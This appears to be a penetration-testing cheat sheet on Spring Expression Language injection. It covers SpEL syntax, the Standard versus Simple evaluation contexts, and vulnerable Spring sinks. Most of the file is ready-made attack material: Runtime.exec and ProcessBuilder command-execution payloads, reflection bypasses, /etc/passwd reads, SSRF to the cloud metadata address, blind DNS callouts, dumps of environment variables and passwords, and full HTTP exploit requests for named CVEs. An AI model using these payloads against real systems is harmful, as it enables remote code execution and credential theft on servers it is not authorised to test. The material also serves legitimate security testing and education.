# SpEL — Spring Expression Language injection

SpEL is Spring's expression engine. When a `SpelExpressionParser` evaluates
attacker-influenced input against a `StandardEvaluationContext`, you get RCE — because
SpEL has the `T(...)` type operator, `new`, method calls, and bean references. This file
covers the SpEL object model, every Spring sink/context, the sandbox, and CVE payloads.
Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal. **RCE lab-only;
probe with `7*7` and use your own OOB host.**

---

## SpEL object model & syntax

- **`T(fqcn)`** — type reference → static fields/methods:
  `T(java.lang.Runtime).getRuntime()`, `T(java.lang.System).getenv()`. **SpEL-only; a
  surviving `T(...)` is your SpEL fingerprint.**
- **`new fqcn(args)`** — constructor: `new java.lang.ProcessBuilder(...)`.
- **`#{ … }`** — *template* expression wrapper (Spring value templates, Thymeleaf).
- **`${ … }`** — Spring **property placeholder** (resolved by `PropertySourcesPlaceholderConfigurer`
  *before* SpEL). ⚑ In `@Value("#{...}")` the `${...}` is property substitution and the
  `#{...}` is SpEL — injection into the resolved property can reach the SpEL pass.
- **`#var`** — a variable set on the context (`#root`, `#this`, named vars); method args.
- **`#root` / `#this`** — the root/current evaluation object. Useful when you can't name a
  type but can reach objects already on the context.
- **`@beanName`** — bean reference (`@environment`, `@systemProperties`) when a
  `BeanResolver` is set (common in Spring Security / web contexts).
- **Collection/array literals** — `{1,2,3}`, `new String[]{'bash','-c','id'}`.

### The two evaluation contexts (the whole sandbox story)
- **`StandardEvaluationContext`** — **no sandbox.** Full `T(...)`, `new`, reflection, bean
  access. If the app uses this with user input → instant RCE. This is the default for a
  bare `parser.parseExpression(x).getValue()`.
- **`SimpleEvaluationContext`** — **locked down.** No type references, no `new`, no bean
  resolution; only property/method access on supplied root objects. Modern Spring defaults
  moved many sinks to this. Bypass requires a gadget object already reachable on the root
  (`06-waf-and-sandbox-bypass.md`).

⚑ Fingerprint the context first: if `T(java.lang.Math).random()` evaluates → Standard
context → RCE path open. If it throws `SpelEvaluationException: EL1005E` (type cannot be
found) but `7*7` works → likely `SimpleEvaluationContext` → hunt for a root-object gadget.

---

## Core RCE payloads

**▸ Static Runtime exec (the canonical) ★★**
```
T(java.lang.Runtime).getRuntime().exec('id')
T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/bash','-c','id'})
#{T(java.lang.Runtime).getRuntime().exec('whoami')}
```

**▸ ProcessBuilder with output capture ★**
```
new java.lang.ProcessBuilder(new String[]{'bash','-c','id'}).start()
T(org.apache.commons.io.IOUtils).toString(new java.lang.ProcessBuilder({'bash','-c','id'}).start().getInputStream())
```

**▸ Read stdout inline (no OOB needed)**
```
new java.io.BufferedReader(new java.io.InputStreamReader(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())).readLine()
```

**▸ Reflection (type-filter / signature bypass)**
```
#{''.getClass().forName('java.lang.Runtime').getMethod('exec',''.getClass()).invoke(T(java.lang.Runtime).getRuntime(),'id')}
```

**▸ File read / write / SSRF**
```
new java.util.Scanner(new java.io.File('/etc/passwd')).useDelimiter('\\A').next()
new java.net.URL('http://169.254.169.254/latest/meta-data/').openStream()
T(java.net.InetAddress).getByName('‹ID›.oast.site')                        (blind DNS confirm)
```

**▸ Secret / environment dump**
```
T(java.lang.System).getenv()
#{@environment.getProperty('spring.datasource.password')}                   (needs BeanResolver)
#{@systemProperties['user.dir']}
```

---

## The Spring contexts where SpEL injection lives

### 1. `@Value` and property-driven SpEL
`@Value("#{ ‹expr› }")` where the expression text is built from a property an attacker can
influence (externalized config, a profile, a request-set property). Also any app code doing
`new SpelExpressionParser().parseExpression(userControlled).getValue(ctx)`.

### 2. Spring Data derived queries — `@Query` / `@Aggregation` SpEL placeholders ★
Repositories allow SpEL in query strings via `?#{...}` (positional) and `:#{...}` (named):
```java
@Query("{ 'name' : ?#{[0]} }")           // MongoDB — [0] is arg 0
List<User> findByName(String name);
```
If the method argument is concatenated into the SpEL rather than bound as a parameter, a
value that closes the SpEL and opens a `T(...)` executes. Affected families:
- **MongoDB** — CVE-2024-38807 (unsanitized `@Query`/`@Aggregation` placeholders).
- **JPA** — `@Query` with `?#{#…}` and a value flowing into the expression.
- **Elasticsearch** — string-based query-method arguments (2026 advisory).
- **Spring Data REST** — SpEL via a JSON-Patch **map key** (2026 advisory).
```
findByName?name=foo'}, '$where': 'T(java.lang.Runtime)...   // escape the query SpEL (lab)
```

### 3. Spring Security expression annotations ★
`@PreAuthorize`, `@PostAuthorize`, `@PreFilter`, `@PostFilter`, and web-security
`ELRequestMatcher`/`WebExpressionAuthorizationManager` all compile SpEL. Injection happens
when the annotation/matcher expression is **built from a request value** rather than being a
static string:
```
@PreAuthorize("hasRole('" + userRole + "')")    // userRole="x') or T(java.lang.Runtime)...('id')=='"
```
- **CVE-2026-59273** — Spring Security `ELRequestMatcher` evaluated a request-derived SpEL
  with an unrestricted context → RCE ([spring.io](https://spring.io/security/CVE-2026-59273)).

### 4. Spring Cloud Function — routing-expression header ★ (CVE-2022-22963)
`RoutingFunction` evaluates the `spring.cloud.function.routing-expression` HTTP header as
SpEL:
```
POST /functionRouter HTTP/1.1
spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec("touch /tmp/pwn")
Content-Type: text/plain

data
```
*Affected:* Spring Cloud Function 3.1.6, 3.2.2 and earlier.

### 5. Spring Cloud Gateway — Actuator route filter (CVE-2022-22947 / CVE-2025-41253)
With the Gateway actuator exposed, add a route whose filter contains SpEL, refresh, and
trigger it:
```
POST /actuator/gateway/routes/hacktest
{"id":"hacktest","filters":[{"name":"AddResponseHeader","args":{"name":"Result",
"value":"#{new String(T(java.lang.Runtime).getRuntime().exec(new String[]{'id'}).getInputStream().readAllBytes())}"}}],
"uri":"http://example.com"}
POST /actuator/gateway/refresh
GET  /hacktest     → response header carries command output
DELETE /actuator/gateway/routes/hacktest   (clean up)
```
*CVE-2025-41253* is a later Gateway SpEL injection in route configuration (Oct 2025).

### 6. Spring AI — vector-store filter (CVE-2026-22738)
`SimpleVectorStore` evaluated metadata/filter input as SpEL against the default
(unrestricted) context → unauth RCE (CVSS 9.8). Payload goes in the filter/metadata field
the store evaluates; fix swapped to a restricted context
([TryHackMe writeup](https://tryhackme.com/room/springaicve202622738)).

### 7. Thymeleaf expression-preprocessing `__${ … }__`
Thymeleaf runs SpEL inside `__...__` preprocessing and `th:*` attributes; a user-controlled
fragment/view name that reaches it evaluates SpEL. Engine detail is in
`../ssti/05-java-engines.md`; the SpEL payload is any of the above.

---

## SpEL sandbox-escape notes (SimpleEvaluationContext)

When the context is locked (no `T(...)`/`new`), you need a gadget already on the root:
- A root object exposing a getter that returns something with a dangerous method.
- `@bean` references if a `BeanResolver` is still wired (common in Security contexts) —
  `@environment`, `@systemProperties`, or an app bean with a `exec`-like method.
- Property navigation to a `ClassLoader`/`Class` already reachable, then `forName(...)`.
- CVE-2026-59283: a safety-guard bypass when the SpEL **compiler** is active even under
  `SimpleEvaluationContext` — the compiled path skipped a check. Keep an eye on the context
  *and* whether compilation is on.

Full char/keyword evasion and the `SimpleEvaluationContext` gadget hunt: `06`.

> Copy-paste SpEL library incl. one-liners per CVE: `08-payloads-and-cheatsheet.md`.
> OGNL side: `02`. Detection/engine ID: `01`.
